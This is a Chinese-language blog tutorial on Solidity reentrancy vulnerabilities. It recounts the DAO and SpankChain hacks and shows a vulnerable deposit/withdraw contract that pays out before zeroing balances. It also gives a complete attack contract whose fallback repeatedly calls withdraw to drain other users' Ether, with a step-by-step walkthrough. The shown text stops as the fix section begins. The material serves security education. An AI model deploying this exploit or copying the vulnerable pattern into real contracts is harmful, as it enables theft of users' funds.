---
title: "智能合约安全 · 重入漏洞"
status: "published"
publishedAt: "2023-04-01T12:00:00+08:00"
summary: "对比几种转账方式，结合合约示例分析重入问题和修复建议。"
category: "合约安全案例"
tags: ["合约安全", "Solidity", "重入漏洞", "外部调用"]
---

![文章封面](./images/photo-f4b79414d333.webp)

2016年4月，去中心化的完全自治项目DAO启动，并立刻成为最受欢迎的以太坊项目。在其发布之后不久（2016年6月17日），DAO遭受黑客攻击，黑客利用splitDAO函数中潜伏着递归调用漏洞，通过重入（reentrancy）手法一共盗走300多万ETH，价值1.2亿美元。该事件发生后，以太坊在7月修改源码，帮助DAO转移资金并减少损失，也因此间接造成了以太坊硬分叉（[硬分叉详解](https://learnblockchain.cn/article/5113)）

2017年10月7日上午8时，区块链项目方SpankChain表示，黑客创建了恶意攻击合约，利用智能合约重入漏洞窃取了165.38Ether，价值大约3.8万美元。

## 原理简介

重入漏洞在其他编程语言中都未曾出现，区块链2.0以太坊出现后，智能合约的重入漏洞逐渐进入人们的视野。通俗来讲，重入可以理解为“递归”。

在以太坊智能合约中，调用外部合约或将Ether发送到地址的操作需要合约提交外部调用，这些外部调用可能被攻击劫持，迫使合约进一步执行代码，导致重新进入逻辑。

为了防止以太坊网络被攻击或滥用，智能合约执行的每一步都要消耗gas。如果gas消耗完了（剩余2300gas时），但合约没有完成，合约状态就会回到交易之前。

### 几种转币方式：

- transfer(): 当发送失败时会自动回滚到交易之前的状态，只会传递2300Gas供调用，防止重入
- send（）：当发送失败时会返回false布尔值，只会传递2300Gas供调用，防止重入
- gas().call.vale() : 当发送失败时会返回false布尔值，传递所有可用Gas进行调用（可通过gas（gas_value）进行限制），不能有效防止重入

## 漏洞示例

好了，看完上面的前置知识我相信大家对重入漏洞都有了一个大致的了解，那么在真实的环境中开发者写出什么样的代码会出现重入漏洞呢，下面我们来看一个比较典型的有重入漏洞的代码：

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.3;
contractEtherStore {
mapping(address =>uint)public balances;

functiondeposit()publicpayable {
       balances[msg.sender] += msg.value;
    }
functionwithdraw()public {
uint bal = balances[msg.sender];
require(bal > 0);

        (bool sent, ) = msg.sender.call{value: bal}("");
require(sent, "Failed to send Ether");

        balances[msg.sender] = 0;
    }

// Helper function to check the balance of this contractfunctiongetBalance()publicviewreturns (uint) {
returnaddress(this).balance;
    }
}

```

## 漏洞分析

看到这里大家可能会有疑惑了，上面的代码就是个普通的充提币的合约，凭什么说他有重入攻击呢？我们来看这个合约的 withdraw 函数，这个函数中的转账操作有一个外部调用（msg.sender.call{value: bal}），所以我们就可以认为这个合约是可能有重入漏洞的，但是具体能否产生危害还需要更深入的分析：

1. 所有的外部调用都是不安全的且合约在接收以太的时候会触发 fallback 函数执行相应的逻辑，这是一种隐藏的外部调用，这种隐藏的外部调用是否会造成危害呢？
2. 我们可以看到在 withdraw 函数中是先执行外部调用进行转账后才将账户余额清零的，那我们可不可以在转账外部调用的时候构造一个恶意的逻辑合约在合约执行 balance[msg.sender]=0 之前一直循环调用 withdraw 函数一直提币从而将合约账户清空呢？

下面我们看看攻击者编写的攻击合约中的攻击手法是否与我们的漏洞分析相同：

## 攻击合约

```solidity
contractAttack {
    EtherStorepublic etherStore;

    constructor(address _etherStoreAddress) {
        etherStore = EtherStore(_etherStoreAddress);
    }

// Fallback is called when EtherStore sends Ether to this contract.
    fallback()external payable {
if (address(etherStore).balance >= 1 ether) {
            etherStore.withdraw();
        }
    }

functionattack()externalpayable {
require(msg.value >= 1 ether);
        etherStore.deposit{value: 1 ether}();
        etherStore.withdraw();
    }

// Helper function to check the balance of this contractfunctiongetBalance()publicviewreturns (uint) {
returnaddress(this).balance;
    }
}

```

我们看到 EtherStore 合约是一个充提合约，我们可以在其中充提以太。下面我们将利用攻击合约将 EtherStore 合约中用户的余额清零的：

这里我们将引用三个角色，分别为：

用户：Alice，Bob

攻击者：Eve

1. 部署 EtherStore 合约；
2. 用户 1（Alice）和用户 2（Bob）都分别将 1 个以太币充值到 EtherStore 合约中；
3. 攻击者 Eve 部署 Attack 合约时传入 EtherStore 合约的地址；
4. 攻击者 Eve 调用 Attack.attack 函数，Attack.attack 又调用 EtherStore.deposit 函数，充值 1 个以太币到 EtherStore 合约中，此时 EtherStore 合约中共有 3 个以太，分别为 Alice、Bob 的 2 个以太和攻击者 Eve 刚刚充值进去的 1 个以太。然后 Attack.attack 又调用 EtherStore.withdraw 函数将自己刚刚充值的以太取出，此时 EtherStore 合约中就只剩下 Alice、Bob 的 2 个以太了；
5. 当 Attack.attack 调用 EtherStore.withdraw 提取了先前 Eve 充值的 1 个以太时会触发 Attack.fallback 函数。这时只要 EtherStore 合约中的以太大于或等于 1 Attack.fallback 就会一直调用 EtherStore.withdraw 函数将 EtherStore 合约中的以太提取到 Attack 合约中，直到 EtherStore 合约中的以太小于 1 。这样攻击者 Eve 会得到 EtherStore 合约中剩下的 2 个以太币（Alice、Bob 充值的两枚以太币）。

下面是攻击者的函数调用流程图：

![智能合约安全 · 重入漏洞 · 图 1](./images/figure-01.png)

## 修复建议

看了上面的攻击手法相信大家对重入漏洞都会有一个自己的认知，但是只会攻击可不行，我们的目的是为了防御，那么作为开发人员如何避免写出漏洞代码还有作为审计人员如何快速发现问题代码呢，下面我们就以这两个身份来分析如何防御重入漏洞和如何在代码中快速找出重入漏洞：
